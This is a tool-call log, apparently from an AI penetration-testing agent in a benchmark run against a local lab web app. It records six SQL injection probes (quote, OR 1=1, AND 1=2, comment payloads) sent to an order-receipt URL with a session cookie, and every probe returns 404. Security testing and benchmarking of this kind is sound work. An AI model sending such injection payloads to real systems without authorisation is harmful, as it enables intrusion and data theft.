# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Call ID**: 3MpMhElCtcChwvQXimLV0r07CCj
- **Identifier**: sqli_probe_receipt_id

## Parameters

### Parsed Parameters (YAML)

``````````yaml
concurrent: 1
delay-seconds: 0
form: {}
fuzztag: true
headers:
    Cookie: session=eyJ1c2VyX2lkIjoxMDAzMn0.aw1xPg.twUBd1LSHDAp7p1cNXkFDPse2ek
https: auto
max-body-size: 400
max-requests: 6
method: GET
query: {}
redirect-times: 3
runtime_id: 4da01497-e7b6-404f-a41b-9fa8c8a9e0e0
timeout: 10
url: http://127.0.0.1:32909/order/{{params(p)}}/receipt
variables:
    p:
        - 300123%27
        - 300123%27%20AND%20%271%27%3D%271
        - 300123%20OR%201%3D1
        - 300123%20AND%201%3D2
        - 0%20OR%201%3D1
        - 300123%2F*
``````````

## Execution Result Preview

``````````
RESULT:
{
  "filtered_count": 0,
  "items": [
    {
      "artifact_error": null,
      "body_size": 207,
      "duration_ms": 16,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 1,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/order/300123%27/receipt",
      "preview_truncated": true,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /order/300123%27/receipt HTTP/1.1\r\nHost: 127.0.0.1:32909\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nCookie: session=eyJ1c2VyX2lkIjoxMDAzMn0.aw1xPg.twUBd1LSHDAp7p1cNXkFDPse2ek\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 269,
      "request_truncated": false,
      "response": "HTTP/1.1 404 NOT FOUND\r\nServer: Werkzeug/3.1.8 Python/3.9.25\r\nDate: Mon, 30 Nov 2026 12:52:52 GMT\r\nContent-Type: text/html; charset=utf-8\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nConnection: close\r\nContent-Length: 207\r\n\r\n\u003c!doctype html\u003e\n\u003chtml lang=en\u003e\n\u003ctitle\u003e404 Not Found\u003c/title\u003e\n\u003ch1\u003eNot Found\u003c/h1\u003e\n\u003cp\u003eThe requested URL was not found on the server. If you entered the URL manually please check your spelling and try again.\u003c/p\u003e\n",
      "response_file": "/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261130-204843_pid426896/temp/http-response-4165156351.txt",
      "response_preview": "HTTP/1.1 404 NOT FOUND\r\nServer: Werkzeug/3.1.8 Python/3.9.25\r\nDate: Mon, 30 Nov 2026 12:52:52 GMT\r\nContent-Type: text/html; charset=utf-8\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nConnection: close\r\nContent-Length: 207\r\n\r\n\u003c!doctype html\u003e\n\u003chtml lang=en\u003e\n\u003ctitle\u003e404 Not Found\u003c/title\u003e\n\u003ch1\u003eNot Found\u003c/h1\u003e\n\u003cp\u003eThe requested URL was not found on the server. If you entered the URL man",
      "response_received": true,
      "response_size": 452,
      "response_truncated": false,
      "status_code": 404,
      "transport_error": null,
      "url": "http://127.0.0.1:32909/order/300123%27/receipt"
    },
    {
      "artifact_error": null,
      "body_size": 207,
      "duration_ms": 25,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 2,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/order/300123%27%20AND%20%271%27%3D%271/receipt",
      "preview_truncated": true,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /order/300123%27%20AND%20%271%27%3D%271/receipt HTTP/1.1\r\nHost: 127.0.0.1:32909\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nCookie: session=eyJ1c2VyX2lkIjoxMDAzMn0.aw1xPg.twUBd1LSHDAp7p1cNXkFDPse2ek\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 292,
      "request_truncated": false,
      "response": "HTTP/1.1 404 NOT FOUND\r\nServer: Werkzeug/3.1.8 Python/3.9.25\r\nDate: Mon, 30 Nov 2026 12:52:52 GMT\r\nContent-Type: text/html; charset=utf-8\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nConnection: close\r\nContent-Length: 207\r\n\r\n\u003c!doctype html\u003e\n\u003chtml lang=en\u003e\n\u003ctitle\u003e404 Not Found\u003c/title\u003e\n\u003ch1\u003eNot Found\u003c/h1\u003e\n\u003cp\u003eThe requested URL was not found on the server. If you entered the URL manually please check your spelling and try again.\u003c/p\u003e\n",
      "response_file": "/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261130-204843_pid426896/temp/http-response-1004691389.txt",
      "response_preview": "HTTP/1.1 404 NOT FOUND\r\nServer: Werkzeug/3.1.8 Python/3.9.25\r\nDate: Mon, 30 Nov 2026 12:52:52 GMT\r\nContent-Type: text/html; charset=utf-8\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nConnection: close\r\nContent-Length: 207\r\n\r\n\u003c!doctype html\u003e\n\u003chtml lang=en\u003e\n\u003ctitle\u003e404 Not Found\u003c/title\u003e\n\u003ch1\u003eNot Found\u003c/h1\u003e\n\u003cp\u003eThe requested URL was not found on the server. If you entered the URL man",
      "response_received": true,
      "response_size": 452,
      "response_truncated": false,
      "status_code": 404,
      "transport_error": null,
      "url": "http://127.0.0.1:32909/order/300123%27%20AND%20%271%27%3D%271/receipt"
    },
    {
      "artifact_error": null,
      "body_size": 207,
      "duration_ms": 20,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 3,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/order/300123%20OR%201%3D1/receipt",
      "preview_truncated": true,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /order/300123%20OR%201%3D1/receipt HTTP/1.1\r\nHost: 127.0.0.1:32909\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nCookie: session=eyJ1c2VyX2lkIjoxMDAzMn0.aw1xPg.twUBd1LSHDAp7p1cNXkFDPse2ek\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 279,
      "request_truncated": false,
      "response": "HTTP/1.1 404 NOT FOUND\r\nServer: Werkzeug/3.1.8 Python/3.9.25\r\nDate: Mon, 30 Nov 2026 12:52:52 GMT\r\nContent-Type: text/html; charset=utf-8\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nConnection: close\r\nContent-Length: 207\r\n\r\n\u003c!doctype html\u003e\n\u003chtml lang=en\u003e\n\u003ctitle\u003e404 Not Found\u003c/title\u003e\n\u003ch1\u003eNot Found\u003c/h1\u003e\n\u003cp\u003eThe requested URL was not found on the server. If you entered the URL manually please check your spelling and try again.\u003c/p\u003e\n",
      "response_file": "/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261130-204843_pid426896/temp/http-response-2954054056.txt",
      "response_preview": "HTTP/1.1 404 NOT FOUND\r\nServer: Werkzeug/3.1.8 Python/3.9.25\r\nDate: Mon, 30 Nov 2026 12:52:52 GMT\r\nContent-Type: text/html; charset=utf-8\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nConnection: close\r\nContent-Length: 207\r\n\r\n\u003c!doctype html\u003e\n\u003chtml lang=en\u003e\n\u003ctitle\u003e404 Not Found\u003c/title\u003e\n\u003ch1\u003eNot Found\u003c/h1\u003e\n\u003cp\u003eThe requested URL was not found on the server. If you entered the URL man",
      "response_received": true,
      "response_size": 452,
      "response_truncated": false,
      "status_code": 404,
      "transport_error": null,
      "url": "http://127.0.0.1:32909/order/300123%20OR%201%3D1/receipt"
    },
    {
      "artifact_error": null,
      "body_size": 207,
      "duration_ms": 17,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 4,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/order/300123%20AND%201%3D2/receipt",
      "preview_truncated": true,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /order/300123%20AND%201%3D2/receipt HTTP/1.1\r\nHost: 127.0.0.1:32909\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nCookie: session=eyJ1c2VyX2lkIjoxMDAzMn0.aw1xPg.twUBd1LSHDAp7p1cNXkFDPse2ek\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 280,
      "request_truncated": false,
      "response": "HTTP/1.1 404 NOT FOUND\r\nServer: Werkzeug/3.1.8 Python/3.9.25\r\nDate: Mon, 30 Nov 2026 12:52:52 GMT\r\nContent-Type: text/html; charset=utf-8\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nConnection: close\r\nContent-Length: 207\r\n\r\n\u003c!doctype html\u003e\n\u003chtml lang=en\u003e\n\u003ctitle\u003e404 Not Found\u003c/title\u003e\n\u003ch1\u003eNot Found\u003c/h1\u003e\n\u003cp\u003eThe requested URL was not found on the server. If you entered the URL manually please check your spelling and try again.\u003c/p\u003e\n",
      "response_file": "/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261130-204843_pid426896/temp/http-response-1615210841.txt",
      "response_preview": "HTTP/1.1 404 NOT FOUND\r\nServer: Werkzeug/3.1.8 Python/3.9.25\r\nDate: Mon, 30 Nov 2026 12:52:52 GMT\r\nContent-Type: text/html; charset=utf-8\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nConnection: close\r\nContent-Length: 207\r\n\r\n\u003c!doctype html\u003e\n\u003chtml lang=en\u003e\n\u003ctitle\u003e404 Not Found\u003c/title\u003e\n\u003ch1\u003eNot Found\u003c/h1\u003e\n\u003cp\u003eThe requested URL was not found on the server. If you entered the URL man",
      "response_received": true,
      "response_size": 452,
      "response_truncated": false,
      "status_code": 404,
      "transport_error": null,
      "url": "http://127.0.0.1:32909/order/300123%20AND%201%3D2/receipt"
    },
    {
      "artifact_error": null,
      "body_size": 207,
      "duration_ms": 18,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 5,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/order/0%20OR%201%3D1/receipt",
      "preview_truncated": true,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /order/0%20OR%201%3D1/receipt HTTP/1.1\r\nHost: 127.0.0.1:32909\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nCookie: session=eyJ1c2VyX2lkIjoxMDAzMn0.aw1xPg.twUBd1LSHDAp7p1cNXkFDPse2ek\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 274,
      "request_truncated": false,
      "response": "HTTP/1.1 404 NOT FOUND\r\nServer: Werkzeug/3.1.8 Python/3.9.25\r\nDate: Mon, 30 Nov 2026 12:52:52 GMT\r\nContent-Type: text/html; charset=utf-8\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nConnection: close\r\nContent-Length: 207\r\n\r\n\u003c!doctype html\u003e\n\u003chtml lang=en\u003e\n\u003ctitle\u003e404 Not Found\u003c/title\u003e\n\u003ch1\u003eNot Found\u003c/h1\u003e\n\u003cp\u003eThe requested URL was not found on the server. If you entered the URL manually please check your spelling and try again.\u003c/p\u003e\n",
      "response_file": "/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261130-204843_pid426896/temp/http-response-2229420227.txt",
      "response_preview": "HTTP/1.1 404 NOT FOUND\r\nServer: Werkzeug/3.1.8 Python/3.9.25\r\nDate: Mon, 30 Nov 2026 12:52:52 GMT\r\nContent-Type: text/html; charset=utf-8\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nConnection: close\r\nContent-Length: 207\r\n\r\n\u003c!doctype html\u003e\n\u003chtml lang=en\u003e\n\u003ctitle\u003e404 Not Found\u003c/title\u003e\n\u003ch1\u003eNot Found\u003c/h1\u003e\n\u003cp\u003eThe requested URL was not found on the server. If you entered the URL man",
      "response_received": true,
      "response_size": 452,
      "response_truncated": false,
      "status_code": 404,
      "transport_error": null,
      "url": "http://127.0.0.1:32909/order/0%20OR%201%3D1/receipt"
    },
    {
      "artifact_error": null,
      "body_size": 207,
      "duration_ms": 21,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 6,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/order/300123%2F*/receipt",
      "preview_truncated": true,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /order/300123%2F*/receipt HTTP/1.1\r\nHost: 127.0.0.1:32909\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nCookie: session=eyJ1c2VyX2lkIjoxMDAzMn0.aw1xPg.twUBd1LSHDAp7p1cNXkFDPse2ek\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 270,
      "request_truncated": false,
      "response": "HTTP/1.1 404 NOT FOUND\r\nServer: Werkzeug/3.1.8 Python/3.9.25\r\nDate: Mon, 30 Nov 2026 12:52:52 GMT\r\nContent-Type: text/html; charset=utf-8\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nConnection: close\r\nContent-Length: 207\r\n\r\n\u003c!doctype html\u003e\n\u003chtml lang=en\u003e\n\u003ctitle\u003e404 Not Found\u003c/title\u003e\n\u003ch1\u003eNot Found\u003c/h1\u003e\n\u003cp\u003eThe requested URL was not found on the server. If you entered the URL manually please check your spelling and try again.\u003c/p\u003e\n",
      "response_file": "/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261130-204843_pid426896/temp/http-response-1731395696.txt",
      "response_preview": "HTTP/1.1 404 NOT FOUND\r\nServer: Werkzeug/3.1.8 Python/3.9.25\r\nDate: Mon, 30 Nov 2026 12:52:52 GMT\r\nContent-Type: text/html; charset=utf-8\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nConnection: close\r\nContent-Length: 207\r\n\r\n\u003c!doctype html\u003e\n\u003chtml lang=en\u003e\n\u003ctitle\u003e404 Not Found\u003c/title\u003e\n\u003ch1\u003eNot Found\u003c/h1\u003e\n\u003cp\u003eThe requested URL was not found on the server. If you entered the URL man",
      "response_received": true,
      "response_size": 452,
      "response_truncated": false,
      "status_code": 404,
      "transport_error": null,
      "url": "http://127.0.0.1:32909/order/300123%2F*/receipt"
    }
  ],
  "mode": "multi",
  "output_file": "/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261130-204843_pid426896/temp/http-results-563234249.txt",
  "request_completed_count": 6,
  "request_count": 6,
  "request_sent_count": 6,
  "response_received_count": 6,
  "status_code_distribution": {
    "404": 6
  },
  "transport_error_count": 0
}

OBSERVATIONS:
[info] === HTTP FuzzTag multi-packet test: 6 requests, concurrent=1 ===
[info] [1/6] http://127.0.0.1:32909/order/300123%27/receipt -> status=404, body=207 bytes, duration=16ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [2/6] http://127.0.0.1:32909/order/300123%27%20AND%20%271%27%3D%271/receipt -> status=404, body=207 bytes, duration=25ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [3/6] http://127.0.0.1:32909/order/300123%20OR%201%3D1/receipt -> status=404, body=207 bytes, duration=20ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [4/6] http://127.0.0.1:32909/order/300123%20AND%201%3D2/receipt -> status=404, body=207 bytes, duration=17ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [5/6] http://127.0.0.1:32909/order/0%20OR%201%3D1/receipt -> status=404, body=207 bytes, duration=18ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [6/6] http://127.0.0.1:32909/order/300123%2F*/receipt -> status=404, body=207 bytes, duration=21ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] Results saved to: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261130-204843_pid426896/temp/http-results-563234249.txt
[info] === Batch Request Summary ===
Total: 6, Sent: 6, Responses: 6, Filtered: 0, Transport errors: 0
Status distribution: map[404:6]

--- Request #1 ---
URL: http://127.0.0.1:32909/order/300123%27/receipt
Path: /order/300123%27/receipt
HTTPS: false
Status: 404
Size: 207 bytes
Duration: 16ms
request #1 packet (preview):
GET /order/300123%27/receipt HTTP/1.1
Host: 127.0.0.1:32909
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VyX2lkIjoxMDAzMn0.aw1xPg.twUBd1LSHDAp7p1cNXkFDPse2ek


Full response: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261130-204843_pid426896/temp/http-response-4165156351.txt
Response (truncated):
HTTP/1.1 404 NOT FOUND
Server: Werkzeug/3.1.8 Python/3.9.25
Date: Mon, 30 Nov 2026 12:52:52 GMT
Content-Type: text/html; charset=utf-8
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Connection: close
Content-Length: 207

<!doctype html>
<html lang=en>
<title>404 Not Found</title>
<h1>Not Found</h1>
<p>The requested URL was not found on the server. If you entered the URL man

--- Request #2 ---
URL: http://127.0.0.1:32909/order/300123%27%20AND%20%271%27%3D%271/receipt
Path: /order/300123%27%20AND%20%271%27%3D%271/receipt
HTTPS: false
Status: 404
Size: 207 bytes
Duration: 25ms
request #2 packet (preview):
GET /order/300123%27%20AND%20%271%27%3D%271/receipt HTTP/1.1
Host: 127.0.0.1:32909
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VyX2lkIjoxMDAzMn0.aw1xPg.twUBd1LSHDAp7p1cNXkFDPse2ek


Full response: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261130-204843_pid426896/temp/http-response-1004691389.txt
Response (truncated):
HTTP/1.1 404 NOT FOUND
Server: Werkzeug/3.1.8 Python/3.9.25
Date: Mon, 30 Nov 2026 12:52:52 GMT
Content-Type: text/html; charset=utf-8
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Connection: close
Content-Length: 207

<!doctype html>
<html lang=en>
<title>404 Not Found</title>
<h1>Not Found</h1>
<p>The requested URL was not found on the server. If you entered the URL man

--- Request #3 ---
URL: http://127.0.0.1:32909/order/300123%20OR%201%3D1/receipt
Path: /order/300123%20OR%201%3D1/receipt
HTTPS: false
Status: 404
Size: 207 bytes
Duration: 20ms
request #3 packet (preview):
GET /order/300123%20OR%201%3D1/receipt HTTP/1.1
Host: 127.0.0.1:32909
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VyX2lkIjoxMDAzMn0.aw1xPg.twUBd1LSHDAp7p1cNXkFDPse2ek


Full response: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261130-204843_pid426896/temp/http-response-2954054056.txt
Response (truncated):
HTTP/1.1 404 NOT FOUND
Server: Werkzeug/3.1.8 Python/3.9.25
Date: Mon, 30 Nov 2026 12:52:52 GMT
Content-Type: text/html; charset=utf-8
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Connection: close
Content-Length: 207

<!doctype html>
<html lang=en>
<title>404 Not Found</title>
<h1>Not Found</h1>
<p>The requested URL was not found on the server. If you entered the URL man

--- Request #4 ---
URL: http://127.0.0.1:32909/order/300123%20AND%201%3D2/receipt
Path: /order/300123%20AND%201%3D2/receipt
HTTPS: false
Status: 404
Size: 207 bytes
Duration: 17ms
request #4 packet (preview):
GET /order/300123%20AND%201%3D2/receipt HTTP/1.1
Host: 127.0.0.1:32909
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VyX2lkIjoxMDAzMn0.aw1xPg.twUBd1LSHDAp7p1cNXkFDPse2ek


Full response: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261130-204843_pid426896/temp/http-response-1615210841.txt
Response (truncated):
HTTP/1.1 404 NOT FOUND
Server: Werkzeug/3.1.8 Python/3.9.25
Date: Mon, 30 Nov 2026 12:52:52 GMT
Content-Type: text/html; charset=utf-8
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Connection: close
Content-Length: 207

<!doctype html>
<html lang=en>
<title>404 Not Found</title>
<h1>Not Found</h1>
<p>The requested URL was not found on the server. If you entered the URL man

--- Request #5 ---
URL: http://127.0.0.1:32909/order/0%20OR%201%3D1/receipt
Path: /order/0%20OR%201%3D1/receipt
HTTPS: false
Status: 404
Size: 207 bytes
Duration: 18ms
request #5 packet (preview):
GET /order/0%20OR%201%3D1/receipt HTTP/1.1
Host: 127.0.0.1:32909
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VyX2lkIjoxMDAzMn0.aw1xPg.twUBd1LSHDAp7p1cNXkFDPse2ek


Full response: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261130-204843_pid426896/temp/http-response-2229420227.txt
Response (truncated):
HTTP/1.1 404 NOT FOUND
Server: Werkzeug/3.1.8 Python/3.9.25
Date: Mon, 30 Nov 2026 12:52:52 GMT
Content-Type: text/html; charset=utf-8
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Connection: close
Content-Length: 207

<!doctype html>
<html lang=en>
<title>404 Not Found</title>
<h1>Not Found</h1>
<p>The requested URL was not found on the server. If you entered the URL man

--- Request #6 ---
URL: http://127.0.0.1:32909/order/300123%2F*/receipt
Path: /order/300123%2F*/receipt
HTTPS: false
Status: 404
Size: 207 bytes
Duration: 21ms
request #6 packet (preview):
GET /order/300123%2F*/receipt HTTP/1.1
Host: 127.0.0.1:32909
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VyX2lkIjoxMDAzMn0.aw1xPg.twUBd1LSHDAp7p1cNXkFDPse2ek


Full response: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261130-204843_pid426896/temp/http-response-1731395696.txt
Response (truncated):
HTTP/1.1 404 NOT FOUND
Server: Werkzeug/3.1.8 Python/3.9.25
Date: Mon, 30 Nov 2026 12:52:52 GMT
Content-Type: text/html; charset=utf-8
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Connection: close
Content-Length: 207

<!doctype html>
<html lang=en>
<title>404 Not Found</title>
<h1>Not Found</h1>
<p>The requested URL was not found on the server. If you entered the URL man

=== Results Summary Table ===
Index | Path | Status | Size | Duration | Filter
1 | /order/300123%27/receipt | 404 | 207 | 16ms | 
2 | /order/300123%27%20AND%20%271%27%3D%271/receipt | 404 | 207 | 25ms | 
3 | /order/300123%20OR%201%3D1/receipt | 404 | 207 | 20ms | 
4 | /order/300123%20AND%201%3D2/receipt | 404 | 207 | 17ms | 
5 | /order/0%20OR%201%3D1/receipt | 404 | 207 | 18ms | 
6 | /order/300123%2F*/receipt | 404 | 207 | 21ms | 

[info] multi-packet summary: requests=6, sent=6, responses=6, filtered=0, errors=0, status=map[404:6]


ARTIFACT:
- combined: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261130-204843_pid426896/aispace/1_session_20261130_4da01/task_react-http12700132909every_time_you_-3MpMJJbw/tool_calls/17_do_http_request_sqli_probe_receipt_id/combined_output.txt
- result: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261130-204843_pid426896/aispace/1_session_20261130_4da01/task_react-http12700132909every_time_you_-3MpMJJbw/tool_calls/17_do_http_request_sqli_probe_receipt_id/result.json
``````````

## Artifact Files

- [Combined output](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261130-204843_pid426896/aispace/1_session_20261130_4da01/task_react-http12700132909every_time_you_-3MpMJJbw/tool_calls/17_do_http_request_sqli_probe_receipt_id/combined_output.txt)
- [Stdout](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261130-204843_pid426896/aispace/1_session_20261130_4da01/task_react-http12700132909every_time_you_-3MpMJJbw/tool_calls/17_do_http_request_sqli_probe_receipt_id/stdout.txt)
- [Stderr](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261130-204843_pid426896/aispace/1_session_20261130_4da01/task_react-http12700132909every_time_you_-3MpMJJbw/tool_calls/17_do_http_request_sqli_probe_receipt_id/stderr.txt)
- [Result](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261130-204843_pid426896/aispace/1_session_20261130_4da01/task_react-http12700132909every_time_you_-3MpMJJbw/tool_calls/17_do_http_request_sqli_probe_receipt_id/result.json)
- [Manifest](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261130-204843_pid426896/aispace/1_session_20261130_4da01/task_react-http12700132909every_time_you_-3MpMJJbw/tool_calls/17_do_http_request_sqli_probe_receipt_id/manifest.json)
